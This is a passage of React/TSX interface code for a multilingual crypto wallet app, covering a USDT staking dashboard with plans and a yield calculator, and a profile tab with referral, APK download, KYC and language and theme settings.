                  {/* Compact SVG Chart */}
                  <div className="h-28 w-full pt-1">
                    <svg className="w-full h-full overflow-visible" viewBox="0 0 500 120" preserveAspectRatio="none">
                      <defs>
                        <linearGradient id="chartGradient" x1="0" y1="0" x2="0" y2="1">
                          <stop offset="0%" stopColor="#2997ff" stopOpacity="0.25" />
                          <stop offset="100%" stopColor="#2997ff" stopOpacity="0.00" />
                        </linearGradient>
                      </defs>
                      <line x1="0" y1="30" x2="500" y2="30" stroke="#333336" strokeWidth="0.5" strokeDasharray="3" />
                      <line x1="0" y1="60" x2="500" y2="60" stroke="#333336" strokeWidth="0.5" strokeDasharray="3" />
                      <line x1="0" y1="90" x2="500" y2="90" stroke="#333336" strokeWidth="0.5" strokeDasharray="3" />
                      <path
                        d="M 0 100 Q 100 80 180 90 T 320 60 T 420 50 L 500 45 L 500 120 L 0 120 Z"
                        fill="url(#chartGradient)"
                      />
                      <path
                        d="M 0 100 Q 100 80 180 90 T 320 60 T 420 50 L 500 45"
                        fill="none"
                        stroke="#2997ff"
                        strokeWidth="1.5"
                      />
                      <circle cx="500" cy="45" r="3.5" fill="#2997ff" />
                      <circle cx="500" cy="45" r="6" fill="#2997ff" fillOpacity="0.25" />
                    </svg>
                  </div>

                  <div className="flex justify-between text-[9px] text-[#86868b] font-mono">
                    <span>00:00</span>
                    <span>06:00</span>
                    <span>12:00</span>
                    <span>18:00</span>
                    <span>{lang === 'en' ? 'Now' : lang === 'ps' ? 'اوس' : 'اکنون'}</span>
                  </div>
                </div>

                {/* Compact Active Staking Deposits List */}
                <div className="bg-[#161617] border border-white/10 rounded-2xl p-3.5 space-y-2.5 transition-all">
                  {(() => {
                    const activeDeposits = (wallet.stakingDeposits || []).filter(d => d.status === 'active');
                    return (
                      <>
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-1.5">
                            <h5 className="text-xs font-semibold text-white">
                              {t.myActiveStaking}
                            </h5>
                            <span className="text-[10px] font-mono text-[#2997ff] bg-[#2997ff]/10 border border-[#2997ff]/20 px-1.5 py-0.2 rounded-full">
                              {activeDeposits.length}
                            </span>
                          </div>
                          <span className="text-[10px] text-[#86868b]">{t.liveYieldCalc}</span>
                        </div>

                        {activeDeposits.length === 0 ? (
                          <div className="text-center py-6 px-3 bg-[#1c1c1e] rounded-xl border border-white/5 space-y-1">
                            <PiggyBank className="w-6 h-6 text-[#86868b] mx-auto opacity-40" />
                            <p className="text-xs text-[#d2d2d7] font-medium">{t.noActiveStaking}</p>
                            <p className="text-[10px] text-[#86868b] max-w-xs mx-auto">
                              {t.noActiveStakingDesc}
                            </p>
                          </div>
                        ) : (
                          <div className="space-y-2 max-h-[300px] overflow-y-auto pr-1">
                            {activeDeposits.map((deposit) => (
                              <StakingDepositCard
                                key={deposit.id}
                                deposit={deposit}
                                lang={lang}
                                t={t}
                                claimingDepositId={claimingDepositId}
                                unstakingDepositId={unstakingDepositId}
                                onClaim={handleClaimStakingProfit}
                                onUnstake={handleUnstakeDeposit}
                              />
                            ))}
                          </div>
                        )}
                      </>
                    );
                  })()}
                </div>

              </div>

              {/* RIGHT COLUMN: Staking & Earn Terminal (lg:col-span-7) */}
              <div className="lg:col-span-7 space-y-3">
                <div className="bg-[#161617] border border-white/10 rounded-2xl p-3.5 md:p-4 space-y-3.5 transition-all" id="usdt-staking-section">
                  
                  {/* Header */}
                  <div className="flex items-center justify-between border-b border-white/10 pb-2.5">
                    <div className="flex items-center gap-2.5">
                      <div className="w-8 h-8 rounded-xl bg-[#0071e3]/10 border border-[#0071e3]/20 flex items-center justify-center text-[#2997ff] shrink-0">
                        <Coins className="w-4 h-4 text-[#2997ff]" />
                      </div>
                      <div>
                        <div className="flex items-center gap-2">
                          <h4 className="text-xs md:text-sm font-bold text-white tracking-tight">
                            {t.stakingTitle}
                          </h4>
                        </div>
                        <p className="text-[10px] text-[#86868b] line-clamp-1">
                          {t.stakingDesc}
                        </p>
                      </div>
                    </div>
                  </div>

                  {/* Staking Metrics Summary (3 Compact Boxes) */}
                  {(() => {
                    const { totalActiveStaked, totalEarnedYield, activeDailyEst } = stakingMetrics;

                    return (
                      <div className="grid grid-cols-3 gap-2">
                        <div className="bg-[#1c1c1e] border border-white/10 rounded-xl p-2.5 space-y-0.5">
                          <div className="flex items-center justify-between text-[10px] text-[#86868b]">
                            <span>{t.availableToStake}</span>
                            <Wallet className="w-3 h-3 text-[#2997ff]" />
                          </div>
                          <div className="text-sm md:text-base font-semibold font-mono text-white">
                            ${(wallet.balance || 0).toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                          </div>
                        </div>

                        <div className="bg-[#1c1c1e] border border-white/10 rounded-xl p-2.5 space-y-0.5">
                          <div className="flex items-center justify-between text-[10px] text-[#86868b]">
                            <span>{t.totalStaked}</span>
                            <PiggyBank className="w-3 h-3 text-[#2997ff]" />
                          </div>
                          <div className="text-sm md:text-base font-semibold font-mono text-[#2997ff]">
                            ${totalActiveStaked.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                          </div>
                        </div>

                        <div className="bg-[#1c1c1e] border border-white/10 rounded-xl p-2.5 space-y-0.5">
                          <div className="flex items-center justify-between text-[10px] text-[#86868b]">
                            <span>{t.totalYieldEarned}</span>
                            <Sparkles className="w-3 h-3 text-[#2997ff]" />
                          </div>
                          <div className="text-sm md:text-base font-semibold font-mono text-[#2997ff]">
                            +${totalEarnedYield.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                          </div>
                          {activeDailyEst > 0 && (
                            <div className="text-[9px] text-[#2997ff] font-mono leading-none">
                              +{activeDailyEst.toFixed(3)}/d
                            </div>
                          )}
                        </div>
                      </div>
                    );
                  })()}

                  {/* Compact 4 Staking Plans Grid */}
                  <div className="space-y-2">
                    <div className="flex items-center justify-between">
                      <span className="text-[10px] font-semibold text-white uppercase tracking-wider">
                        {t.selectPlanTitle}
                      </span>
                      <span className="text-[10px] text-[#86868b]">{t.dailyCompounding}</span>
                    </div>

                    <div className="grid grid-cols-2 sm:grid-cols-4 gap-2">
                      {STAKING_PLANS.map((plan) => {
                        const isSelected = selectedStakingPlanId === plan.id;
                        const planBadge = lang === 'en' 
                          ? plan.badge 
                          : lang === 'ps' 
                          ? (plan.id === 'fixed-1m' ? '۱ میاشت' : plan.id === 'fixed-3m' ? '۳ میاشتې' : plan.id === 'fixed-6m' ? '۶ میاشتې' : '۱۲ میاشتې')
                          : (plan.id === 'fixed-1m' ? '۱ ماهه' : plan.id === 'fixed-3m' ? '۳ ماهه' : plan.id === 'fixed-6m' ? '۶ ماهه' : '۱۲ ماهه');
                        
                        const planDuration = lang === 'en'
                          ? plan.durationText
                          : lang === 'ps'
                          ? `${plan.durationDays} ورځې`
                          : `${plan.durationDays} روز`;

                        return (
                          <div
                            key={plan.id}
                            onClick={() => setSelectedStakingPlanId(plan.id)}
                            className={`p-2.5 rounded-xl border transition-all cursor-pointer relative flex flex-col justify-between ${
                              isSelected 
                                ? 'bg-[#1a2332] border-[#2997ff] ring-1 ring-[#2997ff] shadow-[0_0_15px_rgba(41,151,255,0.18)]' 
                                : 'bg-[#1c1c1e] border-white/10 hover:border-white/20 hover:bg-[#222225]'
                            }`}
                          >
                            <div className="space-y-1.5">
                              <div className="flex items-center justify-between">
                                <span className="text-[9px] font-semibold px-1.5 py-0.2 rounded-full border bg-[#2997ff]/10 text-[#2997ff] border-[#2997ff]/20">
                                  {planBadge}
                                </span>
                                {isSelected && (
                                  <span className="w-1.5 h-1.5 rounded-full bg-[#2997ff] animate-ping" />
                                )}
                              </div>

                              <div>
                                <div className="text-base md:text-lg font-bold font-mono text-[#2997ff] tracking-tight">
                                  {plan.apy}%
                                  <span className="text-[9px] font-sans text-[#86868b] mx-1 font-normal">{lang === 'ps' ? 'کلنۍ ګټه' : lang === 'fa' ? 'سود سالانه' : 'APY'}</span>
                                </div>
                              </div>
                            </div>

                            <div className="pt-1.5 mt-1.5 border-t border-white/5 flex items-center justify-between text-[10px] text-[#86868b]">
                              <span>{planDuration}</span>
                              <span className="font-mono text-white/90">{plan.minAmount} USDT</span>
                            </div>
                          </div>
                        );
                      })}
                    </div>
                  </div>

                  {/* Compact Staking Form & Calculator */}
                  {(() => {
                    const currentPlan = STAKING_PLANS.find(p => p.id === selectedStakingPlanId) || STAKING_PLANS[0];
                    const inputNum = parseFloat(stakeAmountInput) || 0;
                    const estDaily = inputNum > 0 ? (inputNum * (currentPlan.apy / 100) / 365) : 0;
                    const periodDays = currentPlan.durationDays || 30;
                    const estPeriodProfit = inputNum > 0 ? (inputNum * (currentPlan.apy / 100) * (periodDays / 365)) : 0;
                    const estTotalPayout = inputNum + estPeriodProfit;
                    const availableBalance = wallet.balance || 0;

                    return (
                      <div className="bg-[#1c1c1e] border border-white/10 rounded-xl p-3 space-y-3">
                        <div className="flex items-center justify-between text-xs">
                          <span className="text-[10px] font-semibold text-white uppercase tracking-wider">
                            {t.enterAmountTitle}
                          </span>
                          <div className="flex items-center gap-1.5 text-[10px] text-[#86868b]">
                            <span>{t.availableBalance}:</span>
                            <button
                              type="button"
                              onClick={() => setStakeAmountInput(availableBalance.toFixed(2))}
                              className="font-mono text-[#2997ff] hover:underline cursor-pointer font-medium"
                            >
                              ${availableBalance.toFixed(2)} USDT
                            </button>
                          </div>
                        </div>

                        <div className="space-y-2">
                          <div className="relative flex items-center">
                            <input
                              type="number"
                              step="any"
                              min={currentPlan.minAmount}
                              value={stakeAmountInput}
                              onChange={(e) => setStakeAmountInput(e.target.value)}
                              placeholder="0.00"
                              className="w-full bg-[#141415] border border-white/15 focus:border-[#2997ff] rounded-xl py-2 px-3 text-white font-mono text-sm focus:outline-none transition-all placeholder:text-[#555]"
                            />
                          </div>

                          {/* Compact Percentage Shortcuts */}
                          <div className="flex items-center gap-1.5">
                            {[0.25, 0.50, 0.75, 1.0].map((pct, idx) => {
                              const labels = ['25%', '50%', '75%', '100%'];
                              return (
                                <button
                                  key={idx}
                                  type="button"
                                  onClick={() => {
                                    const val = pct === 1.0 
                                      ? availableBalance 
                                      : Math.floor(availableBalance * pct * 100) / 100;
                                    setStakeAmountInput(val > 0 ? val.toString() : '');
                                  }}
                                  className="flex-1 py-1 text-[10px] bg-white/5 hover:bg-white/10 border border-white/10 rounded-lg text-[#d2d2d7] hover:text-white transition-all font-mono"
                                >
                                  {labels[idx]}
                                </button>
                              );
                            })}
                          </div>
                        </div>

                        {/* Compact Return Projection Summary */}
                        <div className="bg-[#141415] border border-white/10 rounded-lg p-2.5 grid grid-cols-3 gap-2 text-center">
                          <div className="space-y-0.5">
                            <span className="text-[9px] text-[#86868b] block">{t.estDailyYield}</span>
                            <div className="text-xs font-semibold font-mono text-[#2997ff]">
                              +{estDaily.toFixed(3)}
                            </div>
                          </div>
                          <div className="space-y-0.5 border-x border-white/5">
                            <span className="text-[9px] text-[#86868b] block">
                              {t.estPeriodYield} ({currentPlan.durationDays}{lang === 'en' ? 'd' : lang === 'ps' ? ' ورځې' : ' روز'})
                            </span>
                            <div className="text-xs font-semibold font-mono text-[#2997ff]">
                              +{estPeriodProfit.toFixed(2)}
                            </div>
                          </div>
                          <div className="space-y-0.5">
                            <span className="text-[9px] text-[#86868b] block">{t.estTotalReturn}</span>
                            <div className="text-xs font-semibold font-mono text-white">
                              ${estTotalPayout.toFixed(2)}
                            </div>
                          </div>
                        </div>

                        {/* Staking Status Message */}
                        {stakingStatusMsg && (
                          <div className={`p-2.5 rounded-lg text-[11px] flex items-center gap-2 ${
                            stakingStatusMsg.type === 'success' 
                              ? 'bg-[#2997ff]/10 text-[#2997ff] border border-[#2997ff]/20' 
                              : 'bg-white/10 text-white border border-white/20'
                          }`}>
                            {stakingStatusMsg.type === 'success' ? (
                              <CheckCircle2 className="w-3.5 h-3.5 text-[#2997ff] shrink-0" />
                            ) : (
                              <AlertCircle className="w-3.5 h-3.5 text-white shrink-0" />
                            )}
                            <span>{stakingStatusMsg.text}</span>
                          </div>
                        )}

                        {/* Compact Submit Button */}
                        <button
                          type="button"
                          disabled={isProcessingStake}
                          onClick={handleStakeUsdt}
                          className="w-full py-2.5 bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium rounded-xl text-xs transition-all shadow-sm hover:shadow-[0_4px_15px_rgba(0,113,227,0.3)] disabled:opacity-50 cursor-pointer flex items-center justify-center gap-1.5"
                        >
                          {isProcessingStake ? (
                            <>
                              <RefreshCw className="w-3.5 h-3.5 animate-spin text-white" />
                              <span>{t.submittingStake}</span>
                            </>
                          ) : (
                            <>
                              <Coins className="w-3.5 h-3.5 text-white" />
                              <span>{t.confirmStakingBtn}</span>
                            </>
                          )}
                        </button>
                      </div>
                    );
                  })()}

                </div>
              </div>

            </div>

          </div>
        )}

        {/* ======================================= */}
        {/* 5. PROFILE TAB */}
        {/* ======================================= */}
        {currentTab === 'profile' && (
          <div className="space-y-4 animate-fade-in" id="view-profile">
            
            {/* User credentials banner */}
            <div className={`border rounded-2xl sm:rounded-3xl p-4 sm:p-6 flex items-center justify-between transition-colors ${
              theme === 'light'
                ? 'bg-white border-slate-200 shadow-xs'
                : 'bg-[#161617] border-white/10'
            }`} id="profile-user-card">
              <div className="flex items-center gap-3 sm:gap-4">
                <div className="w-11 h-11 sm:w-14 sm:h-14 rounded-full bg-gradient-to-tr from-[#0071e3] to-[#2997ff] text-white flex items-center justify-center font-semibold text-lg sm:text-xl uppercase shadow-md shrink-0">
                  {wallet.name?.substring(0, 1) || "W"}
                </div>
                <div>
                  <h4 className={`text-base sm:text-lg font-semibold tracking-tight ${
                    theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                  }`}>{wallet.name || (lang === 'en' ? "Primary Account" : lang === 'ps' ? "لومړی حساب" : "حساب اصلی")}</h4>
                  <p className="text-[11px] sm:text-xs text-[#86868b] font-mono mt-0.5">
                    <span className="font-sans text-[#86868b]">{t.accountNumberLabel || (lang === 'en' ? 'Account No:' : lang === 'ps' ? 'د حساب شمېره:' : 'شماره حساب:')}&nbsp;</span>
                    <span className={`font-medium ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>{(wallet.realAccountNo && wallet.realAccountNo !== '172136479' && wallet.realAccountNo !== '330796066' && wallet.realAccountNo !== '284019572' && wallet.realAccountNo !== '484022065') ? wallet.realAccountNo : "335491047"}</span>
                  </p>
                  {/* Email Section from Firebase (بخش email فایربیس) */}
                  <div className="flex items-center gap-1.5 mt-1" id="profile-email-row">
                    <span className="text-[10px] text-[#0071e3] dark:text-[#2997ff] font-sans font-medium flex items-center gap-1 bg-[#0071e3]/10 px-1.5 py-0.5 rounded border border-[#0071e3]/20">
                      <Mail className="w-3 h-3 text-[#0071e3] dark:text-[#2997ff]" />
                      <span>{lang === 'fa' ? 'ایمیل:' : lang === 'ps' ? 'برېښنالیک:' : 'Email:'}</span>
                    </span>
                    <span className={`text-[11px] font-mono font-medium truncate max-w-[200px] sm:max-w-[280px] select-all ${
                      theme === 'light' ? 'text-slate-800' : 'text-slate-200'
                    }`}>
                      {profileEmail || (lang === 'fa' ? 'ثبت نشده' : lang === 'ps' ? 'نه دی ثبت شوی' : 'Not registered')}
                    </span>
                    {profileEmail ? (
                      <button
                        type="button"
                        onClick={(e) => {
                          e.stopPropagation();
                          navigator.clipboard.writeText(profileEmail);
                          triggerToast(lang === 'ps' ? "برېښنالیک کاپي شو" : lang === 'fa' ? "ایمیل کپی شد" : "Email copied");
                        }}
                        className="p-1 hover:text-[#0071e3] transition cursor-pointer text-slate-400"
                        title="Copy Email"
                      >
                        <Copy className="w-3 h-3" />
                      </button>
                    ) : null}
                  </div>
                  {derivedAddresses?.BEP20 && (
                    <div className="flex items-center gap-1.5 mt-1">
                      <span className="text-[10px] text-[#0071e3] dark:text-[#2997ff] font-sans font-medium flex items-center gap-1 bg-[#0071e3]/10 px-1.5 py-0.5 rounded border border-[#0071e3]/20">
                        <span className="w-1 h-1 rounded-full bg-[#0071e3] dark:bg-[#2997ff]"></span>
                        {lang === 'fa' ? 'آدرس بلاکچین:' : lang === 'ps' ? 'بلاکچین ادرس:' : 'On-Chain:'}
                      </span>
                      <span className="text-[11px] font-mono text-slate-400 select-all">
                        {derivedAddresses.BEP20.substring(0, 6)}...{derivedAddresses.BEP20.substring(derivedAddresses.BEP20.length - 4)}
                      </span>
                      <button
                        type="button"
                        onClick={(e) => {
                          e.stopPropagation();
                          navigator.clipboard.writeText(derivedAddresses.BEP20);
                          triggerToast(lang === 'ps' ? "ادرس کاپي شو" : lang === 'fa' ? "آدرس کپی شد" : "Address copied");
                        }}
                        className="p-1 hover:text-[#0071e3] transition cursor-pointer text-slate-400"
                        title="Copy"
                      >
                        <Copy className="w-3 h-3" />
                      </button>
                    </div>
                  )}
                </div>
              </div>
            </div>

            {/* Referral / Invitation System Card in Profile */}
            <div 
              onClick={() => setIsReferralModalOpen(true)}
              className={`border rounded-2xl p-3 sm:p-4 flex items-center justify-between transition-all cursor-pointer group shadow-sm ${
                theme === 'light'
                  ? 'bg-[#fbfbfd] hover:bg-[#f5f5f7] border-slate-200 text-[#1d1d1f]'
                  : 'bg-[#1c1c1e] hover:bg-[#242426] border-white/10 hover:border-white/20 text-[#f5f5f7]'
              }`}
              id="profile-referral-card"
            >
              <div className="flex items-center gap-3 sm:gap-3.5">
                <div className={`w-8 h-8 sm:w-10 sm:h-10 rounded-xl sm:rounded-2xl flex items-center justify-center shrink-0 border ${
                  theme === 'light'
                    ? 'bg-blue-50 text-[#0071e3] border-blue-100'
                    : 'bg-gradient-to-tr from-purple-500/20 to-blue-500/20 text-[#2997ff] border-white/10'
                }`}>
                  <Gift className="w-4 h-4 sm:w-5 sm:h-5" />
                </div>
                <div>
                  <div className="flex items-center gap-2">
                    <span className={`text-xs sm:text-sm font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                      <span className="md:hidden">{lang === 'en' ? 'Referral Code' : lang === 'ps' ? 'د معرف کوډ' : 'کد معرف'}</span>
                      <span className="hidden md:inline">{t.giftCardReferral}</span>
                    </span>
                    <span className="text-[9px] sm:text-[10px] bg-[#0071e3] text-white px-1.5 sm:px-2 py-0.5 rounded-full font-medium">
                      <span className="md:hidden">10% BONUS</span>
                      <span className="hidden md:inline">{t.referralBonusBadge}</span>
                    </span>
                  </div>
                  <span className={`text-[11px] sm:text-xs mt-0.5 hidden md:block ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                    {t.referralCode}: <span className={`font-mono font-medium ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>{wallet.referralCode || generateReferralCode(wallet.walletId, wallet.realAccountNo)}</span> ({wallet.referralCount || (wallet.referrals?.length || 0)} {t.invitedMembers})
                  </span>
                </div>
              </div>
              <div className="flex items-center gap-2 shrink-0">
                <span className="text-[11px] sm:text-xs text-[#0071e3] dark:text-[#2997ff] font-mono font-semibold hidden sm:inline">+${(wallet.referralRewardTotal || (wallet.referrals?.length ? wallet.referrals.reduce((s: number, r: any) => s + (parseFloat(r.reward) || 0), 0) : 0)).toFixed(2)}</span>
                <ChevronRight className={`w-4 h-4 text-[#86868b] group-hover:text-[#0071e3] transition-all ${isRtl ? 'rotate-180 group-hover:-translate-x-1' : 'group-hover:translate-x-1'}`} />
              </div>
            </div>

            {/* Download Android App (APK) Card */}
            <div 
              className={`border rounded-2xl p-3.5 sm:p-5 flex flex-col sm:flex-row items-start sm:items-center justify-between gap-3.5 transition-all shadow-sm ${
                theme === 'light'
                  ? 'bg-gradient-to-r from-blue-50/80 via-white to-sky-50/40 border-blue-200 text-[#1d1d1f]'
                  : 'bg-gradient-to-r from-[#0071e3]/10 via-[#161617] to-[#1a1a1c] border-[#0071e3]/20 text-[#f5f5f7]'
              }`}
              id="profile-apk-download-card"
            >
              <div className="flex items-center gap-3 sm:gap-3.5">
                <div className={`w-9 h-9 sm:w-11 sm:h-11 rounded-xl sm:rounded-2xl flex items-center justify-center shrink-0 border ${
                  theme === 'light'
                    ? 'bg-blue-100 text-[#0071e3] border-blue-200'
                    : 'bg-[#0071e3]/15 text-[#2997ff] border-[#0071e3]/30'
                }`}>
                  <Download className="w-4 h-4 sm:w-5 sm:h-5" />
                </div>
                <div>
                  <div className="flex items-center gap-2">
                    <span className={`text-xs sm:text-sm font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                      {lang === 'fa' ? 'دانلود برنامه' : lang === 'ps' ? 'د اپلیکیشن ډاونلوډ' : 'Download App'}
                    </span>
                  </div>
                  <p className={`text-[11px] sm:text-xs mt-0.5 ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>
                    {lang === 'fa' 
                      ? 'دانلود مستقیم و نصب بدون واسطه برنامه Mafad' 
                      : lang === 'ps' 
                      ? 'د Mafad اپلیکیشن مستقیم ډاونلوډ او نصبول' 
                      : 'Direct download and installation of Mafad application'}
                  </p>
                </div>
              </div>

              <a
                href={APP_CONFIG.apkDownloadUrl}
                download={APP_CONFIG.apkFileName}
                target="_blank"
                rel="noopener noreferrer"
                className="w-full sm:w-auto px-4 py-2.5 rounded-xl bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium text-xs flex items-center justify-center gap-2 transition-all shadow-sm cursor-pointer shrink-0"
              >
                <Download className="w-3.5 h-3.5" />
                <span>{lang === 'fa' ? 'دانلود برنامه' : lang === 'ps' ? 'د اپلیکیشن ډاونلوډ' : 'Download App'}</span>
              </a>
            </div>

            {/* Identity Verification (KYC) System */}
            <IdentityVerification 
              wallet={wallet} 
              onUpdateWalletState={onUpdateWalletState} 
            />

            {/* App Settings block */}
            <div className={`border rounded-2xl overflow-hidden transition-colors ${
              theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
            }`} id="app-settings-panel">
              <div className={`p-3 sm:p-4 border-b text-xs sm:text-sm font-normal uppercase tracking-wider ${
                theme === 'light' ? 'bg-slate-50 border-slate-200 text-slate-500' : 'bg-[#1e1e20]/60 border-[#222224] text-slate-400'
              }`}>
                {t.appSettings}
              </div>
              <div className={`divide-y ${theme === 'light' ? 'divide-slate-200' : 'divide-[#222224]'}`}>

                {/* Language Switcher Setting Drawer / Accordion */}
                <div className="text-xs sm:text-sm" id="row-language-setting">
                  <div 
                    onClick={() => setIsLanguageDrawerOpen(!isLanguageDrawerOpen)}
                    className={`flex items-center justify-between p-3 sm:p-4 cursor-pointer transition-colors select-none ${
                      theme === 'light' ? 'hover:bg-slate-50' : 'hover:bg-white/[0.03]'
                    }`}
                  >
                    <div className="flex items-center gap-2.5 sm:gap-3">
                      <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                        theme === 'light' ? 'bg-slate-100 text-[#0071e3]' : 'bg-[#222224] text-[#2997ff]'
                      }`}>
                        <Globe className="w-3.5 h-3.5 sm:w-4 sm:h-4" />
                      </div>
                      <div>
                        <span className={`font-normal block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>{t.languageSelect}</span>
                      </div>
                    </div>
                    <div className={`flex items-center gap-2 border px-2.5 sm:px-3 py-1 sm:py-1.5 rounded-xl transition-all ${
                      theme === 'light' 
                        ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-[#1d1d1f]' 
                        : 'bg-[#1e1e20] hover:bg-[#28282a] border-white/10 text-white'
                    }`}>
                      <span className="text-xs sm:text-sm">
                        {LANGUAGE_OPTIONS.find((opt) => opt.code === lang)?.flag}
                      </span>
                      <span className="text-[11px] sm:text-xs font-medium">
                        {LANGUAGE_OPTIONS.find((opt) => opt.code === lang)?.nativeName}
                      </span>
                      <ChevronDown className={`w-3.5 h-3.5 text-slate-400 transition-transform duration-200 ${isLanguageDrawerOpen ? 'rotate-180 text-[#0071e3]' : ''}`} />
                    </div>
                  </div>

                  {/* Drawer List (کشو) */}
                  {isLanguageDrawerOpen && (
                    <div className={`px-3 sm:px-4 pb-3.5 pt-1 space-y-1.5 animate-fade-in border-t ${
                      theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-black/20 border-white/5'
                    }`}>
                      {LANGUAGE_OPTIONS.map((opt) => {
                        const isSelected = lang === opt.code;
                        return (
                          <button
                            key={opt.code}
                            type="button"
                            onClick={() => {
                              changeLanguage(opt.code);
                              setIsLanguageDrawerOpen(false);
                            }}
                            className={`w-full flex items-center justify-between p-2 sm:p-2.5 rounded-xl text-xs font-medium transition-all cursor-pointer ${
                              isSelected
                                ? 'bg-[#0071e3] text-white shadow-sm'
                                : theme === 'light'
                                ? 'bg-white hover:bg-slate-100 text-slate-700 border border-slate-200'
                                : 'bg-[#1e1e20] hover:bg-[#28282a] text-slate-300'
                            }`}
                          >
                            <div className="flex items-center gap-2">
                              <span className="text-base">{opt.flag}</span>
                              <span className="font-semibold">{opt.nativeName}</span>
                              <span className={`text-[10px] ${isSelected ? 'text-white/80' : 'text-slate-500'}`}>({opt.label})</span>
                            </div>
                            {isSelected && <Check className="w-4 h-4 text-white" />}
                          </button>
                        );
                      })}
                    </div>
                  )}
                </div>

                {/* Appearance Theme Row (Dark / Light) */}
                <div className="flex items-center justify-between p-3 sm:p-4 text-xs sm:text-sm" id="row-theme-setting">
                  <div className="flex items-center gap-2.5 sm:gap-3">
                    <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                      theme === 'light' ? 'bg-amber-100 text-amber-600' : 'bg-[#222224] text-indigo-400'
                    }`}>
                      {theme === 'light' ? (
                        <Sun className="w-3.5 h-3.5 sm:w-4 sm:h-4 text-amber-500" />
                      ) : (
                        <Moon className="w-3.5 h-3.5 sm:w-4 sm:h-4 text-indigo-400" />
                      )}
                    </div>
                    <div>
                      <span className={`font-normal block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                        {lang === 'fa' ? 'حالت تاریک و روشن' : lang === 'ps' ? 'تاره او روښانه حالت' : 'Dark & Light Mode'}
                      </span>
                    </div>
                  </div>

                  <div className={`flex items-center p-0.5 rounded-xl border ${
                    theme === 'light' ? 'bg-slate-100 border-slate-200' : 'bg-[#1e1e20] border-white/10'
                  }`}>
                    <button
                      type="button"
                      onClick={() => setTheme('light')}
                      className={`flex items-center gap-1.5 px-2.5 sm:px-3 py-1 sm:py-1.5 rounded-lg text-xs font-medium transition-all cursor-pointer ${
                        theme === 'light'
                          ? 'bg-white text-[#1d1d1f] shadow-xs font-semibold'
                          : 'text-slate-400 hover:text-white'
                      }`}
                    >
                      <Sun className="w-3.5 h-3.5 text-amber-500" />
                      <span>{lang === 'fa' ? 'روشن' : lang === 'ps' ? 'روښانه' : 'Light'}</span>
                    </button>
                    <button
                      type="button"
                      onClick={() => setTheme('dark')}
                      className={`flex items-center gap-1.5 px-2.5 sm:px-3 py-1 sm:py-1.5 rounded-lg text-xs font-medium transition-all cursor-pointer ${
                        theme === 'dark'
                          ? 'bg-[#0071e3] text-white shadow-xs font-semibold'
                          : 'text-slate-600 hover:text-slate-900'
                      }`}
                    >
                      <Moon className="w-3.5 h-3.5 text-indigo-300" />
                      <span>{lang === 'fa' ? 'تاریک' : lang === 'ps' ? 'تاره' : 'Dark'}</span>
                    </button>
                  </div>
                </div>

                {/* Account Type Row */}
                <div className="flex items-center justify-between p-3 sm:p-4 text-xs sm:text-sm">
                  <div className="flex items-center gap-2.5 sm:gap-3">
                    <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                      theme === 'light' ? 'bg-slate-100 text-[#0071e3]' : 'bg-[#222224] text-[#2997ff]'
                    }`}>
                      <ShieldCheck className="w-3.5 h-3.5 sm:w-4 sm:h-4" />
                    </div>
                    <div>
                      <span className={`font-normal block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>{t.tradingAccountType}</span>
                    </div>
                  </div>
                  <span className={`text-xs sm:text-sm font-mono px-2 sm:px-2.5 py-0.5 sm:py-1 rounded font-normal uppercase ${
                    theme === 'light' ? 'text-slate-800 bg-slate-100 border border-slate-200' : 'text-white bg-white/10'
                  }`}>
                    {t.realAccountLevel}
                  </span>
                </div>

                {/* Account Email Row from Firebase (بخش email فایربیس) */}
                <div className="flex items-center justify-between p-3 sm:p-4 text-xs sm:text-sm border-t border-slate-100 dark:border-white/[0.04]">
                  <div className="flex items-center gap-2.5 sm:gap-3">
                    <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                      theme === 'light' ? 'bg-[#0071e3]/10 text-[#0071e3]' : 'bg-[#0071e3]/15 text-[#2997ff]'
                    }`}>
                      <Mail className="w-3.5 h-3.5 sm:w-4 sm:h-4 text-[#0071e3] dark:text-[#2997ff]" />
                    </div>
                    <div>
                      <span className={`font-normal block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                        {lang === 'fa' ? 'ایمیل حساب' : lang === 'ps' ? 'د حساب برېښنالیک' : 'Account Email'}
                      </span>
                    </div>
                  </div>
                  <div className="flex items-center gap-1.5">
                    <span className={`text-xs sm:text-sm font-mono px-2 sm:px-2.5 py-0.5 sm:py-1 rounded font-medium select-all ${
                      theme === 'light' ? 'text-slate-800 bg-slate-100 border border-slate-200' : 'text-white bg-white/10'
                    }`}>
                      {profileEmail || (lang === 'fa' ? 'ثبت نشده' : lang === 'ps' ? 'نه دی ثبت شوی' : 'Not registered')}
                    </span>
                    {profileEmail ? (
                      <button
                        type="button"
                        onClick={(e) => {
                          e.stopPropagation();
                          navigator.clipboard.writeText(profileEmail);
